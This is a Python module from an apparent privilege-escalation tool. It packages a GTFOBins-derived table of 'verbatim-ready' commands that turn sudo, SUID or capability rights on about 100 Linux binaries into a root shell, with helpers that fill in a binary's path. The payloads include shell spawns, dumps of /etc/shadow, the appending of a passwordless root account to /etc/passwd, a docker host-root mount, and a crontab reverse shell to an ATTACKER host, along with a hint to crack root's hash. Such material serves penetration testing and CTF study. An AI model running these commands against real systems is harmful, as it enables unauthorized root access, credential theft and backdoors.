"""A curated slice of GTFOBins: how a given binary becomes a root shell when it
runs with extra privilege (via sudo, the SUID bit, or a Linux capability).

Payloads are verbatim-ready. The placeholder {p} is the binary's full path.
Data derived from https://gtfobins.github.io (CC BY 3.0); see CREDITS.md.

shortcut: a hand-picked ~50 binaries, not the full GTFOBins set. Add more entries
here when a box has a SUID/sudo binary rootcause does not yet know.
"""
from __future__ import annotations

import re

# For each binary: {function: command-template}. Functions we use:
#   sudo  - full command to run (you already have the sudo right to this binary)
#   suid  - full command to run (binary has the SUID bit, euid=root)
#   capabilities - full command (binary has cap_setuid+ep or similar)
GTFOBINS: dict[str, dict[str, str]] = {
    # --- shells & language interpreters -------------------------------------
    "bash": {"sudo": "sudo {p}", "suid": "{p} -p"},
    "sh": {"sudo": "sudo {p}", "suid": "{p} -p"},
    "dash": {"sudo": "sudo {p}", "suid": "{p} -p"},
    "zsh": {"sudo": "sudo {p}", "suid": "{p}"},
    "ksh": {"sudo": "sudo {p}", "suid": "{p} -p"},
    "python": {
        "sudo": "sudo {p} -c 'import os; os.system(\"/bin/sh\")'",
        "suid": "{p} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
        "capabilities": "{p} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
    },
    "python2": {
        "sudo": "sudo {p} -c 'import os; os.system(\"/bin/sh\")'",
        "suid": "{p} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
        "capabilities": "{p} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
    },
    "python3": {
        "sudo": "sudo {p} -c 'import os; os.system(\"/bin/sh\")'",
        "suid": "{p} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
        "capabilities": "{p} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
    },
    "perl": {
        "sudo": "sudo {p} -e 'exec \"/bin/sh\";'",
        "suid": "{p} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'",
        "capabilities": "{p} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'",
    },
    "ruby": {
        "sudo": "sudo {p} -e 'exec \"/bin/sh\"'",
        "suid": "{p} -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'",
    },
    "php": {"sudo": "sudo {p} -r 'system(\"/bin/sh\");'"},
    "lua": {
        "sudo": "sudo {p} -e 'os.execute(\"/bin/sh\")'",
        "suid": "{p} -e 'os.execute(\"/bin/sh\")'",
    },
    "node": {
        "sudo": "sudo {p} -e 'require(\"child_process\").spawn(\"/bin/sh\",{stdio:[0,1,2]})'",
        "suid": "{p} -e 'require(\"child_process\").spawn(\"/bin/sh\",{stdio:[0,1,2]})'",
    },
    "awk": {"sudo": "sudo {p} 'BEGIN {system(\"/bin/sh\")}'", "suid": "{p} 'BEGIN {system(\"/bin/sh\")}'"},
    "gawk": {"sudo": "sudo {p} 'BEGIN {system(\"/bin/sh\")}'", "suid": "{p} 'BEGIN {system(\"/bin/sh\")}'"},
    # --- editors & pagers ---------------------------------------------------
    "vim": {
        "sudo": "sudo {p} -c ':!/bin/sh'",
        "suid": "{p} -c ':py3 import os; os.setuid(0); os.execl(\"/bin/sh\",\"sh\",\"-c\",\"reset; exec sh\")'",
    },
    "vi": {"sudo": "sudo {p} -c ':!/bin/sh'"},
    "rvim": {"sudo": "sudo {p} -c ':!/bin/sh'"},
    "nano": {"sudo": "sudo {p}", "suid": "{p}"},
    "ed": {"sudo": "sudo {p}", "suid": "{p}"},
    "less": {"sudo": "sudo {p} /etc/profile", "suid": "{p} /etc/profile"},
    "more": {"sudo": "sudo {p} /etc/profile"},
    "man": {"sudo": "sudo {p} man"},
    "pico": {"sudo": "sudo {p}"},
    # --- file / archive / transfer -----------------------------------------
    "find": {
        "sudo": "sudo {p} . -exec /bin/sh \\; -quit",
        "suid": "{p} . -exec /bin/sh -p \\; -quit",
    },
    "tar": {"sudo": "sudo {p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh"},
    "zip": {"sudo": "TF=$(mktemp -u); sudo {p} $TF /etc/hosts -T -TT 'sh #'"},
    "env": {"sudo": "sudo {p} /bin/sh", "suid": "{p} /bin/sh -p"},
    "nmap": {"sudo": "TF=$(mktemp); echo 'os.execute(\"/bin/sh\")' > $TF; sudo {p} --script=$TF"},
    "iftop": {"sudo": "sudo {p}", "suid": "{p}"},
    "apache2": {"sudo": "sudo {p} -f /etc/shadow"},
    "strace": {"sudo": "sudo {p} -o /dev/null /bin/sh", "suid": "{p} -o /dev/null /bin/sh -p"},
    "scp": {"sudo": "TF=$(mktemp); echo 'sh 0<&2 1>&2' > $TF; chmod +x \"$TF\"; sudo {p} -S $TF a b:"},
    "openssl": {"sudo": "sudo {p} enc -in /etc/shadow"},
    "curl": {"sudo": "sudo {p} file:///etc/shadow"},
    "cp": {"suid": "# write primitive: overwrite a root-owned file, e.g. forge /etc/passwd then su"},
    "tee": {"sudo": "echo 'hacker::0:0::/root:/bin/sh' | sudo {p} -a /etc/passwd"},
    "dd": {"sudo": "echo 'hacker::0:0::/root:/bin/sh' | sudo {p} of=/etc/passwd oflag=append conv=notrunc"},
    "sed": {"sudo": "sudo {p} -n '1e exec sh 1>&0' /etc/hosts"},
    "xargs": {"sudo": "sudo {p} -a /dev/null /bin/sh", "suid": "{p} -a /dev/null /bin/sh -p"},
    "socat": {"sudo": "sudo {p} stdin exec:/bin/sh"},
    "git": {"sudo": "sudo {p} -p help config  # then: !/bin/sh"},
    # --- system / service management ---------------------------------------
    "gdb": {
        "sudo": "sudo {p} -nx -ex 'python import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")' -ex quit",
        "suid": "{p} -nx -ex 'python import os; os.setuid(0); os.execl(\"/bin/sh\",\"sh\",\"-p\")' -ex quit",
        "capabilities": "{p} -nx -ex 'python import os; os.setuid(0); os.execl(\"/bin/sh\",\"sh\",\"-p\")' -ex quit",
    },
    "make": {"sudo": "COMMAND='/bin/sh'; sudo {p} -s --eval=$'x:\\n\\t-'\"$COMMAND\""},
    "gcc": {"sudo": "sudo {p} -wrapper /bin/sh,-s ."},
    "emacs": {"sudo": "sudo {p} -Q -nw --eval '(term \"/bin/sh\")'"},
    "screen": {"sudo": "sudo {p}"},
    "rlwrap": {"sudo": "sudo {p} /bin/sh"},
    "logsave": {"sudo": "sudo {p} /dev/null /bin/sh", "suid": "{p} /dev/null /bin/sh -p"},
    "taskset": {"sudo": "sudo {p} 1 /bin/sh", "suid": "{p} 1 /bin/sh -p"},
    "cpulimit": {"sudo": "sudo {p} -l 100 -f -- /bin/sh"},
    "pkexec": {"sudo": "sudo {p} /bin/sh"},
    "ftp": {"sudo": "sudo {p}"},
    "wget": {"sudo": "TF=$(mktemp); printf '#!/bin/sh\\n/bin/sh 1>&0 2>&0\\n' > $TF; chmod +x $TF; sudo {p} --use-askpass=$TF 0"},
    "tcpdump": {"sudo": "echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' > /tmp/x.sh; chmod +x /tmp/x.sh; sudo {p} -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/x.sh -Z root; /tmp/rootbash -p"},
    "systemctl": {"sudo": "# create a unit whose ExecStart runs your command, then: sudo {p} link /path/to/unit && sudo {p} start <unit>"},
    "journalctl": {"sudo": "sudo {p}  # pages via less; then: !/bin/sh"},
    "apt": {"sudo": "sudo {p} changelog apt  # then: !/bin/sh"},
    "apt-get": {"sudo": "sudo {p} update -o APT::Update::Pre-Invoke::=/bin/sh"},
    "docker": {"sudo": "sudo {p} run -v /:/mnt --rm -it alpine chroot /mnt sh"},
    "mount": {"sudo": "# if allowed: mount a crafted image, or abuse to read/write root files"},
    "crontab": {"sudo": "sudo {p} -e  # add: * * * * * /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'"},
    "flock": {"sudo": "sudo {p} -u / /bin/sh"},
    "ionice": {"sudo": "sudo {p} /bin/sh"},
    "nice": {"sudo": "sudo {p} /bin/sh"},
    "timeout": {"sudo": "sudo {p} --foreground 7d /bin/sh"},
    "stdbuf": {"sudo": "sudo {p} -i0 /bin/sh"},
    "watch": {"sudo": "sudo {p} -x sh -c 'reset; exec sh 1>&0 2>&0'"},
    # --- more shell spawners -----------------------------------------------
    "capsh": {"sudo": "sudo {p} --gid=0 --uid=0 --", "suid": "{p} --gid=0 --uid=0 --"},
    "aa-exec": {"sudo": "sudo {p} /bin/sh"},
    "setarch": {"sudo": "sudo {p} $(arch) /bin/sh", "suid": "{p} $(arch) /bin/sh -p"},
    "unshare": {"sudo": "sudo {p} -r /bin/sh", "suid": "{p} -r /bin/sh"},
    "chroot": {"sudo": "sudo {p} / /bin/sh"},
    "tmux": {"sudo": "sudo {p}"},
    "expect": {"sudo": "sudo {p} -c 'spawn /bin/sh;interact'", "suid": "{p} -c 'spawn /bin/sh;interact'"},
    "tclsh": {"sudo": "sudo {p}"},
    "csh": {"sudo": "sudo {p}", "suid": "{p} -b"},
    "tcsh": {"sudo": "sudo {p}", "suid": "{p} -b"},
    "fish": {"sudo": "sudo {p}", "suid": "{p}"},
    "ash": {"sudo": "sudo {p}", "suid": "{p}"},
    "busybox": {"sudo": "sudo {p} sh", "suid": "{p} sh"},
    "start-stop-daemon": {"sudo": "sudo {p} -n x -S -x /bin/sh -- -p",
                          "suid": "{p} -n x -S -x /bin/sh -- -p"},
    "rsync": {"sudo": "sudo {p} -e 'sh -c \"sh 0<&2 1>&2\"' 127.0.0.1:/dev/null"},
    "mysql": {"sudo": "sudo {p} -e '\\! /bin/sh'"},
    "sqlite3": {"sudo": "sudo {p} /dev/null '.shell /bin/sh'"},
    "psql": {"sudo": "sudo {p}"},
    "pip": {"sudo": "TF=$(mktemp -d); echo \"import os;os.execl('/bin/sh','sh')\" > $TF/setup.py; sudo {p} install $TF"},
    # --- read primitives: run as root to read any file (e.g. dump /etc/shadow) ---
    "cat": {"sudo": "sudo {p} /etc/shadow"},
    "head": {"sudo": "sudo {p} /etc/shadow"},
    "tail": {"sudo": "sudo {p} -n+1 /etc/shadow"},
    "base64": {"sudo": "sudo {p} /etc/shadow | base64 -d"},
    "base32": {"sudo": "sudo {p} /etc/shadow | base32 -d"},
    "xxd": {"sudo": "sudo {p} /etc/shadow | xxd -r"},
    "od": {"sudo": "sudo {p} -An -c /etc/shadow"},
    "hexdump": {"sudo": "sudo {p} -C /etc/shadow"},
    "sort": {"sudo": "sudo {p} /etc/shadow"},
    "grep": {"sudo": "sudo {p} '' /etc/shadow"},
    "strings": {"sudo": "sudo {p} /etc/shadow"},
    "tac": {"sudo": "sudo {p} /etc/shadow"},
    "nl": {"sudo": "sudo {p} /etc/shadow"},
    "cut": {"sudo": "sudo {p} -d: -f1- /etc/shadow"},
    # --- one more shell spawner --------------------------------------------
    "ssh": {"sudo": "sudo {p} -o ProxyCommand=';sh 0<&2 1>&2' x"},
}

# Binaries whose exploit is a file read/write primitive, not a direct shell.
# Flag them clearly so the user knows to expect manual steps.
# genuine write-only primitives: their payload writes a file as root (e.g. append
# to /etc/passwd), it is not a shell. Editors/sed are listed in GTFOBINS with a
# shell-spawning payload, so they are shells, not write primitives.
WRITE_PRIMITIVE = {"cp", "tee", "dd"}
READ_PRIMITIVE = {"cat", "head", "tail", "base64", "base32", "xxd", "od", "hexdump",
                  "sort", "grep", "strings", "tac", "nl", "cut", "apache2", "openssl", "curl"}

# Binaries that need an interactive follow-up keystroke after the command runs.
HINTS = {
    "less": "inside the pager, type:  !/bin/sh",
    "more": "inside the pager, type:  !/bin/sh  (needs output taller than the screen)",
    "man": "inside the pager, type:  !/bin/sh",
    "journalctl": "when it pages, type:  !/bin/sh",
    "git": "at the pager, type:  !/bin/sh",
    "nano": "press ^R then ^X and run:  reset; sh 1>&0 2>&0",
    "ed": "type:  !/bin/sh",
    "vi": "if :! is blocked, try:  :set shell=/bin/sh  then  :shell",
    "psql": "at the prompt, type:  \\! /bin/sh",
    "tclsh": "at the % prompt, type:  exec /bin/sh <@stdin >@stdout 2>@stderr",
    "ftp": "at the ftp> prompt, type:  !/bin/sh",
    "iftop": "once iftop is running, press  !  then type:  /bin/sh",
    "apache2": "the config 'syntax error' leaks the file's FIRST line — for /etc/shadow that's root's hash; crack it",
}


# Distro-specific names that are really a known binary.
ALIASES = {"vim.basic": "vim", "vim.tiny": "vim", "view": "vim", "rview": "vim",
           "mawk": "awk", "python3m": "python3", "cc": "gcc", "g++": "gcc"}


def normalise(name: str) -> str:
    """Map a path or versioned name to a GTFOBins key (/usr/bin/python3.11 -> python3)."""
    base = name.rsplit("/", 1)[-1]
    if base in GTFOBINS:
        return base
    if base in ALIASES:
        return ALIASES[base]
    m = re.match(r"(python[23]?)", base)  # python3.11 -> python3, python2.7 -> python2
    if m and m.group(1) in GTFOBINS:
        return m.group(1)
    stripped = base.rstrip("0123456789.")
    if stripped in GTFOBINS:
        return stripped
    return base


def lookup(name: str, function: str) -> str | None:
    """Return a ready command for (binary, function), or None if unknown."""
    entry = GTFOBINS.get(normalise(name))
    if not entry:
        return None
    tmpl = entry.get(function)
    # payloads contain literal shell braces, so a plain replace beats str.format
    return tmpl.replace("{p}", name) if tmpl else None
